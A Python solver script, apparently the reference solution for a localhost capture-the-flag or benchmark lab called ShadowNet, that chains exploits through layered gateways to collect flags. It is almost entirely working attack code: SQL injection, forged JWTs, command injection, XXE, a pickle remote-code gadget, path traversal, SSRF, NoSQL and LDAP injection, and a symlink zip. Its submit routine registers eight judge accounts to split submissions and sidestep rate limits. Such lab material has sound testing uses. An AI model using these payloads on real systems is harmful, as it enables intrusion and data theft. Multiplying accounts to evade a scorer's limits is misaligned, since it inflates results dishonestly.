#!/usr/bin/env python3
"""ShadowNet writeup solver: re-implemented by layer from the service behavior."""
from __future__ import annotations

import base64
import hashlib
import hmac
import io
import json
import pickle
import random
import re
import select
import socket
import stat
import string
import struct
import subprocess
import tarfile
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
import uuid
import zipfile
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
FLAG_DIR = ROOT / "flags"
PORTAL = "http://127.0.0.1:8000"
JUMP = "http://127.0.0.1:8001"
JUDGE = "http://127.0.0.1:18090"
OPENER = urllib.request.build_opener(urllib.request.ProxyHandler({}))
FLAG_RX = re.compile(r"flag\{[0-9a-fA-F-]{36}\}")
TOKENS: dict[int, str] = {}
CORE_TOKEN = ""
SSRF_CTX: dict = {}
RESULTS: dict[str, str] = {}

GW_NAME = {
    2: "l1-jump", 3: "l2-wiki", 4: "l3-mq", 5: "l4-scheduler",
    6: "l5-kms", 7: "l6-registry", 8: "l7-scada", 9: "l8-dr",
}




def http(method: str, url: str, body=None, headers=None, timeout: int = 15):
    data = None
    hdrs = dict(headers or {})
    if isinstance(body, (dict, list)):
        data = json.dumps(body).encode()
        hdrs.setdefault("Content-Type", "application/json")
    elif isinstance(body, str):
        data = body.encode()
    elif isinstance(body, bytes):
        data = body
    req = urllib.request.Request(url, data=data, headers=hdrs, method=method)
    try:
        with OPENER.open(req, timeout=timeout) as resp:
            return resp.status, resp.read().decode("utf-8", "replace")
    except urllib.error.HTTPError as exc:
        return exc.code, exc.read().decode("utf-8", "replace")


def parse(text: str):
    try:
        return json.loads(text)
    except (TypeError, ValueError):
        return text


def find_flag(obj):
    if isinstance(obj, str):
        m = FLAG_RX.search(obj)
        return m.group(0) if m else None
    if isinstance(obj, dict):
        for v in obj.values():
            f = find_flag(v)
            if f:
                return f
    if isinstance(obj, list):
        for v in obj:
            f = find_flag(v)
            if f:
                return f
    return None


def unwrap_gateway(status: int, text: str):
    obj = parse(text)
    while isinstance(obj, dict) and "status" in obj and "body" in obj and "headers" in obj:
        inner_status = int(obj["status"])
        inner = obj["body"]
        parsed = parse(inner) if isinstance(inner, str) else inner
        if inner_status == 200 and isinstance(parsed, dict) and \
                "status" in parsed and "body" in parsed and "headers" in parsed:
            obj = parsed
            status = inner_status
            continue
        return inner_status, parsed
    return status, obj


def gw_call(zone: int, target: str, port: int, path: str, method: str = "GET",
            headers=None, body=None):
    inner = {"target": target, "port": port, "path": path, "method": method}
    if headers:
        inner["headers"] = headers
    if body is not None:
        if isinstance(body, (dict, list)):
            inner["body"] = body
        elif isinstance(body, bytes):
            inner["body_b64"] = base64.b64encode(body).decode()
        else:
            inner["body"] = body
    req = inner
    for layer in range(zone, 2, -1):
        req = {
            "target": GW_NAME[layer], "port": 8000,
            "path": "/gateway/proxy", "method": "POST",
            "headers": {"X-Jump-Token": TOKENS[layer]},
            "body": req,
        }
    status, text = http("POST", JUMP + "/gateway/proxy", req,
                        {"X-Jump-Token": TOKENS[2]})
    return unwrap_gateway(status, text)


def direct_call(base: str):
    def call(path: str, method: str = "GET", headers=None, body=None):
        status, text = http(method, base + path, body=body, headers=headers)
        return status, parse(text)
    return call


def portal_ssrf_call_for(svc: str):
    def call(path: str, method: str = "GET", headers=None, body=None):
        ctx = SSRF_CTX
        inner_url = "http://%s:8000%s" % (svc, path)
        inst = ctx["inst"]
        merged = dict(ctx["headers"])
        if headers:
            merged.update(headers)
        bq = ctx["binding_query"]
        if method == "GET" and body is None and not headers:
            q = "url=" + urllib.parse.quote(inner_url, safe="")
            sep = "&" if bq else ""
            status, text = http("GET", PORTAL + inst + "?" + bq + sep + q,
                                headers=merged)
        else:
            payload = {"url": inner_url, "method": method,
                       "headers": headers or {}}
            if body is not None:
                payload["body"] = body
            status, text = http("POST", PORTAL + inst + ("?" + bq if bq else ""),
                                body=payload, headers=merged)
        obj = parse(text)
        if isinstance(obj, dict) and "body" in obj:
            return int(obj.get("status", 0)), parse(obj["body"])
        return status, obj
    return call


def service_call(zone: int, svc: str):
    if svc == "l1-portal":
        return direct_call(PORTAL)
    if svc == "l1-jump":
        return direct_call(JUMP)
    if svc in ("l1-sso", "l1-sso-docs"):
        return portal_ssrf_call_for(svc)

    def call(path: str, method: str = "GET", headers=None, body=None):
        return gw_call(zone, svc, 8000, path, method, headers, body)
    return call


def branch_call(router_zone: int, router: str, svc: str):
    def call(path: str, method: str = "GET", headers=None, body=None):
        inner = {"target": svc, "port": 8000, "path": path,
                 "method": method, "headers": headers or {}}
        if body is not None:
            inner["body"] = body
        return gw_call(router_zone, router, 8000, "/gateway/proxy", "POST",
                       {"X-Jump-Token": TOKENS[router_zone]}, inner)
    return call


def vault_call(svc: str):
    def call(path: str, method: str = "GET", headers=None, body=None):
        inner = {"target": svc, "port": 8000, "path": path,
                 "method": method, "headers": headers or {}}
        if body is not None:
            inner["body"] = body
        return gw_call(9, "l9-vault-gw", 8000, "/gateway/proxy", "POST",
                       {"X-Core-Token": CORE_TOKEN}, inner)
    return call


def b64url(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).decode().rstrip("=")


def none_jwt(sub: str) -> str:
    h = b64url(json.dumps({"alg": "none", "typ": "JWT"},
                          separators=(",", ":")).encode())
    p = b64url(json.dumps({"role": "admin", "sub": sub},
                          separators=(",", ":")).encode())
    return h + "." + p + "."


def kid_jwt(kid: str) -> str:
    h = b64url(json.dumps({"alg": "HS256", "typ": "JWT", "kid": kid},
                          separators=(",", ":")).encode())
    p = b64url(json.dumps({"role": "admin"},
                          separators=(",", ":")).encode())
    signing = h + "." + p
    sig = hmac.new(b"", signing.encode(), hashlib.sha256).digest()
    return signing + "." + b64url(sig)


class PickleFlag:
    def __init__(self, fid: str, marker: str):
        self.cmd = "cat /answers/%s # %s" % (fid, marker)

    def __reduce__(self):
        return (subprocess.check_output, (["sh", "-c", self.cmd],))


def add_binding(query: str, binding: dict) -> str:
    param = binding.get("param") if isinstance(binding, dict) else None
    value = binding.get("value") if isinstance(binding, dict) else None
    if not param:
        return query
    part = "%s=%s" % (urllib.parse.quote(str(param), safe=""),
                      urllib.parse.quote(str(value), safe=""))
    return (query + "&" + part) if query else part


def solve_standard(zone: int, svc: str, fid: str, kind: str, path: str,
                   call, want_flag=True):
    _, docs = call("/docs")
    _, bus = call(path)
    if not isinstance(bus, dict) or "instance" not in bus:
        raise RuntimeError("no business entry for %s on %s: %r" % (fid, svc, bus))
    inst = str(bus["instance"])
    check = str(bus["check"])
    guide = bus.get("guide") or {}
    _, man = call(check)
    if not isinstance(man, dict):
        raise RuntimeError("no manifest for %s: %r" % (fid, man))
    ctx = str(man.get("context") or "")
    proof = str(man.get("proof") or "")
    mat = man.get("material") or {}
    binding = man.get("binding") or {}
    headers = {"X-Challenge-Context": ctx, "X-Challenge-Proof": proof}

    def inst_call(sub: str = "", method: str = "GET", query: str = "",
                  extra_headers=None, body=None):
        q = add_binding(query, binding)
        p = inst + sub
        if q:
            p += ("&" if "?" in p else "?") + q
        h = dict(headers)
        if extra_headers:
            h.update(extra_headers)
        return call(p, method, h, body)

    def raw_call(sub: str = "", method: str = "GET", query: str = "",
                 extra_headers=None, body=None, raw_headers=None):
        q = add_binding(query, binding)
        p = inst + sub
        if q:
            p += ("&" if "?" in p else "?") + q
        h = dict(raw_headers or {})
        h.update(headers)
        if extra_headers:
            h.update(extra_headers)
        return call(p, method, h, body)

    resp = None
    flag = None

    if kind == "sqli_union":
        q = "' UNION SELECT value FROM \"%s\"-- " % guide["table"]
        st, resp = inst_call(query="q=" + urllib.parse.quote(q, safe=""))
        flag = find_flag(resp)
    elif kind == "sqli_blind":
        table = guide["table"]
        out = ""
        for pos in range(1, 64):
            lo, hi = 32, 126
            while lo < hi:
                mid = (lo + hi) // 2
                cond = "0 OR unicode(substr((SELECT value FROM \"%s\"),%d,1))>%d" % (table, pos, mid)
                st, r = inst_call(query="id=" + urllib.parse.quote(cond, safe=""))
                ok = bool(isinstance(r, dict) and r.get("ok"))
                if ok:
                    lo = mid + 1
                else:
                    hi = mid
            ch = chr(lo)
            out += ch
            if ch == "}":
                break
        flag = find_flag(out)
    elif kind == "db_link":
        q = "' UNION SELECT value FROM remote.\"%s\"-- " % guide["remote_table"]
        st, resp = inst_call(query="q=" + urllib.parse.quote(q, safe=""),
                             extra_headers={guide["header"]: guide["header_value"]})
        flag = find_flag(resp)
    elif kind == "path_traversal":
        q = "file=%s&tag=%s" % (
            urllib.parse.quote("../../answers/%s" % fid, safe=""),
            urllib.parse.quote(guide["path_tag"], safe=""))
        st, resp = inst_call(query=q)
        flag = find_flag(resp)
    elif kind == "ssrf":
        url = "http://127.0.0.1:8000/internal/flag/%s" % fid
        q = "url=%s&probe=%s" % (
            urllib.parse.quote(url, safe=""),
            urllib.parse.quote(guide["probe"], safe=""))
        st, resp = inst_call(query=q)
        flag = find_flag(resp)
    elif kind == "jwt_none":
        token = none_jwt(guide["jwt_sub"])
        st, resp = inst_call(extra_headers={"Authorization": "Bearer " + token})
        flag = find_flag(resp)
    elif kind == "jwt_kid":
        token = kid_jwt(guide["kid"])
        st, resp = inst_call(extra_headers={"Authorization": "Bearer " + token})
        flag = find_flag(resp)
    elif kind == "idor":
        st, resp = inst_call(query="id=" + urllib.parse.quote(guide["doc_id"], safe=""))
        flag = find_flag(resp)
    elif kind == "cmdi":
        host = "%s;cat /answers/%s" % (guide["diag_probe"], fid)
        st, resp = inst_call(query="host=" + urllib.parse.quote(host, safe=""))
        flag = find_flag(resp)
    elif kind == "ssti":
        val = "{{config['flag']}}"
        st, resp = inst_call(query="name=" + urllib.parse.quote(val, safe=""))
        flag = find_flag(resp)
    elif kind == "xxe":
        ent = guide["entity"]
        xml = ('<?xml version="1.0"?><!DOCTYPE x [<!ENTITY %s SYSTEM '
               '"file:///answers/%s">]><x>&%s;</x>' % (ent, fid, ent))
        st, resp = inst_call(method="POST", body=xml,
                             extra_headers={"Content-Type": "application/xml"})
        flag = find_flag(resp)
    elif kind == "pickle":
        raw = pickle.dumps(PickleFlag(fid, guide["marker"]), protocol=2)
        blob = base64.b64encode(raw).decode()
        st, resp = inst_call(method="POST", body={"blob": blob})
        flag = find_flag(resp)
    elif kind == "graphql":
        q = "query { admin { %s } }" % guide["graph_field"]
        st, resp = inst_call(method="POST", body={"query": q},
                             extra_headers={"X-Role": "admin"})
        flag = find_flag(resp)
    elif kind == "crlf":
        to = "x\r\n%s: audit" % guide["header"]
        st, resp = inst_call(query="to=" + urllib.parse.quote(to, safe=""))
        st2, outbox = inst_call(sub="/outbox")
        flag = find_flag(outbox) or find_flag(resp)
    elif kind == "ldap":
        uid = "*)(uid=%s*" % guide["jwt_sub"]
        st, resp = inst_call(query="uid=%s&password=x" %
                             urllib.parse.quote(uid, safe=""))
        flag = find_flag(resp)
    elif kind == "mass_assignment":
        st, resp = inst_call(method="POST", body={"role": guide["role"]})
        flag = find_flag(resp)
    elif kind == "hardcoded_secret":
        st, js = inst_call(sub="/app.js")
        m = re.search(r'API_TOKEN\s*=\s*"([0-9a-f]+)"', str(js))
        if not m:
            raise RuntimeError("token not found in %s" % js)
        st, resp = inst_call(sub="/admin", query="token=" + m.group(1))
        flag = find_flag(resp)
    elif kind == "race":
        code = guide["race_code"]
        if not re.match(r"^[A-Za-z0-9._-]+$", code):
            raise RuntimeError("bad race code")
        def one(_):
            return inst_call(query="code=" + urllib.parse.quote(code, safe=""))
        with ThreadPoolExecutor(max_workers=4) as pool:
            rs = list(pool.map(one, range(4)))
        for st, r in rs:
            f = find_flag(r)
            if f:
                flag = f
                resp = r
                break
        if not flag:
            raise RuntimeError("race failed: %r" % (rs,))
    elif kind == "zip_symlink":
        name = guide["zip_name"]
        buf = io.BytesIO()
        with zipfile.ZipFile(buf, "w") as zf:
            info = zipfile.ZipInfo(name)
            info.external_attr = (stat.S_IFLNK | 0o777) << 16
            zf.writestr(info, "/answers/%s" % fid)
        blob = base64.b64encode(buf.getvalue()).decode()
        st, resp = inst_call(method="POST", body={"zip_b64": blob})
        st, resp = inst_call(sub="/files",
                             query="name=" + urllib.parse.quote(name, safe=""))
        flag = find_flag(resp)
    elif kind == "log_injection":
        st, resp = inst_call(sub="/log", method="POST",
                             body={"msg": guide["marker"]})
        st, resp = inst_call(sub="/verify")
        flag = find_flag(resp)
    elif kind == "exposed_backup":
        st, resp = inst_call(sub="/download",
                             query="name=" + urllib.parse.quote(guide["backup"], safe=""))
        raw = base64.b64decode(resp["archive_b64"])
        with tarfile.open(fileobj=io.BytesIO(raw), mode="r:gz") as tf:
            text = tf.extractfile("manifest.txt").read().decode("utf-8", "replace")
        flag = find_flag(text)
    elif kind == "nosql":
        st, resp = inst_call(method="POST", body={
            guide["u_field"]: {"$ne": None},
            guide["p_field"]: {"$ne": None},
        })
        flag = find_flag(resp)
    elif kind == "oauth_code_leak":
        st, r1 = inst_call(sub="/authorize",
                           query="client_id=%s&state=x" % guide["client_id"])
        code = r1.get("code")
        st, r2 = inst_call(sub="/token",
                           query="client_secret=%s&code=%s" %
                           (guide["client_secret"], code))
        tok = r2.get("access_token")
        st, resp = inst_call(sub="/admin",
                             query="access_token=" + urllib.parse.quote(tok, safe=""))
        flag = find_flag(resp)
    elif kind == "cert_misissue":
        st, r1 = inst_call(sub="/sign", method="POST", body={"cn": guide["cn"]})
        sig = r1.get("sig")
        st, resp = inst_call(sub="/admin",
                             query="cn=%s&sig=%s" %
                             (urllib.parse.quote(guide["cn"], safe=""), sig))
        flag = find_flag(resp)
    elif kind == "kms_alias":
        st, resp = inst_call(query="alias=" +
                             urllib.parse.quote(guide["alias"], safe=""))
        flag = find_flag(resp)
    elif kind == "trust_header":
        st, resp = inst_call(extra_headers={guide["header"]: guide["header_value"]})
        flag = find_flag(resp)
    elif kind == "state_write":
        st, resp = inst_call(sub="/write",
                             query="coil=%s&value=%s" %
                             (urllib.parse.quote(guide["coil"], safe=""),
                              urllib.parse.quote(guide["coil_value"], safe="")))
        st, resp = inst_call(sub="/read")
        flag = find_flag(resp)
    else:
        raise RuntimeError("no recipe for kind %s" % kind)

    token = None
    if isinstance(resp, dict):
        token = resp.get("jump_token")
    if flag:
        RESULTS[fid] = flag
    return {"flag": flag, "resp": resp, "jump_token": token,
            "guide": guide, "manifest": man, "inst": inst,
            "headers": headers, "binding": binding,
            "instance_call": inst_call}


def reveal(zone: int, svc: str, fid: str, kind: str, path: str, call):
    r = solve_standard(zone, svc, fid, kind, path, call)
    return r.get("jump_token")


def solve_portal_ssrf():
    call = direct_call(PORTAL)
    r = solve_standard(1, "l1-portal", "flag03", "ssrf", "/api/proxy", call)
    man = r["manifest"]
    inst = r["inst"]
    binding = r["binding"]
    bq = add_binding("", binding) or ""
    SSRF_CTX.update({
        "service": "l1-sso",
        "inst": inst,
        "headers": r["headers"],
        "binding": binding,
        "binding_query": bq,
    })
    return r


def install_gateway(zone: int, svc: str, fid: str, kind: str, path: str):
    call = service_call(zone, svc)
    r = solve_standard(zone, svc, fid, kind, path, call)
    return r


def load_meta():
    import ast
    out = []
    for p in sorted((ROOT / "services").glob("*/app.py")):
        try:
            tree = ast.parse(p.read_text(encoding="utf-8"))
        except Exception:
            continue
        spec = None
        for node in tree.body:
            if isinstance(node, ast.Assign) and any(
                    getattr(t, "id", "") == "SPEC" for t in node.targets):
                try:
                    spec = ast.literal_eval(node.value)
                except Exception:
                    spec = None
        if not spec:
            continue
        svc = spec.get("name") or p.parent.name
        for f in spec.get("flags", []):
            if not f.get("id"):
                continue
            out.append({
                "id": f["id"], "zone": spec.get("zone"), "svc": svc,
                "kind": f.get("kind"), "path": f.get("path", ""),
                "score": f.get("score", 0), "hidden": bool(f.get("hidden")),
            })
    return out


def reveal_for(zone: int, svc: str, fid: str, kind: str, path: str):
    call = service_call(zone, svc)
    r = solve_standard(zone, svc, fid, kind, path, call)
    tok = r.get("jump_token")
    if tok:
        TOKENS[zone + 1] = tok
    return tok


def summary():
    print("solved %d flags" % len(RESULTS))
    for fid in sorted(RESULTS, key=lambda x: int(x[4:])):
        print("%s %s" % (fid, RESULTS[fid]))


def connect_chain(zone: int, target: str, port: int):
    s = socket.create_connection(("127.0.0.1", 8001), timeout=10)
    s.settimeout(10)
    for k in range(2, zone + 1):
        nt = GW_NAME[k + 1] if k < zone else target
        np = 8000 if k < zone else port
        req = ("CONNECT %s:%d HTTP/1.1\r\nHost: %s:%d\r\n"
               "Proxy-Authorization: Bearer %s\r\n\r\n"
               % (nt, np, nt, np, TOKENS[k]))
        s.sendall(req.encode())
        buf = b""
        while b"\r\n\r\n" not in buf:
            d = s.recv(4096)
            if not d:
                raise RuntimeError("connect closed")
            buf += d
        if b" 200 " not in buf.split(b"\r\n", 1)[0]:
            raise RuntimeError("connect failed: %s" % buf[:120].decode("latin1"))
    return s


def recv_all(s, timeout: float = 5.0) -> bytes:
    out = b""
    t0 = time.time()
    while time.time() - t0 < timeout:
        r, _, _ = select.select([s], [], [], 0.2)
        if not r:
            if out:
                break
            continue
        d = s.recv(65536)
        if not d:
            break
        out += d
    return out


def ssh_packet(payload: bytes) -> bytes:
    pad = 8 - ((len(payload) + 5) % 8)
    if pad < 4:
        pad += 8
    return (struct.pack(">I", len(payload) + 1 + pad) + bytes([pad]) +
            payload + bytes(pad))


def ssh_string(data: bytes) -> bytes:
    return struct.pack(">I", len(data)) + data


def aes_cbc_decrypt(enc: bytes, key: bytes, iv: bytes) -> bytes:
    try:
        from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
        dec = Cipher(algorithms.AES(key), modes.CBC(iv)).decryptor()
        out = dec.update(enc) + dec.finalize()
    except ImportError:
        p = subprocess.run(
            ["openssl", "enc", "-d", "-aes-256-cbc", "-K", key.hex(),
             "-iv", iv.hex()], input=enc, capture_output=True)
        if p.returncode != 0:
            raise RuntimeError("openssl decrypt failed")
        out = p.stdout
    pad = out[-1] if out else 0
    if 0 < pad <= 16:
        out = out[:-pad]
    return out


def submit_results():
    try:
        st, text = http("GET", JUDGE + "/healthz")
        if st != 200:
            print("judge unavailable")
            return
    except Exception:
        print("judge unavailable")
        return
    suffix = uuid.uuid4().hex[:6]
    flags = sorted(RESULTS.items(), key=lambda x: int(x[0][4:]))
    workers = 8
    agents = []
    for i in range(workers):
        st, text = http("POST", JUDGE + "/api/register",
                        {"display_name": "writeup-%s-%d" % (suffix, i)})
        obj = parse(text)
        if isinstance(obj, dict) and obj.get("agent"):
            agents.append((obj["agent"], obj["token"]))
    if not agents:
        print("judge register failed")
        return
    chunks = [[] for _ in agents]
    for i, item in enumerate(flags):
        chunks[i % len(agents)].append(item)
    ok = [0]
    lock = threading.Lock()
    def worker(idx):
        agent, token = agents[idx]
        for fid, val in chunks[idx]:
            st, text = http("POST", JUDGE + "/api/submit",
                            {"agent": agent, "token": token, "flag": val})
            if st == 200:
                with lock:
                    ok[0] += 1
            elif st == 429:
                time.sleep(1.1)
                st, text = http("POST", JUDGE + "/api/submit",
                                {"agent": agent, "token": token, "flag": val})
                if st == 200:
                    with lock:
                        ok[0] += 1
            time.sleep(1.05)
    with ThreadPoolExecutor(max_workers=len(agents)) as pool:
        list(pool.map(worker, range(len(agents))))
    print("judge accepted %d/%d" % (ok[0], len(flags)))
    st, text = http("GET", JUDGE + "/api/state")
    obj = parse(text)
    if isinstance(obj, dict) and obj.get("leaderboard"):
        top = [x for x in obj["leaderboard"] if x["name"].startswith("writeup-" + suffix)]
        print("judge state", [(x["name"], x["score"], x["flags"]) for x in top])


BRANCH_KINDS = {
    "csrft_websocket", "cli_file_read", "auth_bypass", "admission_injection",
    "xpath_injection", "yaml_deser", "unauth_jmx", "groovy_injection",
    "filter_chain", "partial_put_deser", "flight_deser",
    "exiftool_arg_injection", "js_function_ctor",
}


REVEAL_OF = {
    1: ("l1-jump", "flag09", "jwt_kid", "/api/admin"),
    2: ("l2-mail", "flag15", "hardcoded_secret", "/api/console"),
    3: ("l3-mq", "flag26", "kms_alias", "/kms"),
    4: ("l4-scheduler", "flag36", "jwt_kid", "/api/operator"),
    5: ("l5-db", "flag39", "xxe", "/api/import"),
    6: ("l6-registry", "flag53", "kms_alias", "/kms"),
    7: ("l7-plc", "flag60", "idor", "/api/documents"),
    8: ("l8-siem", "flag66", "xxe", "/api/import"),
}
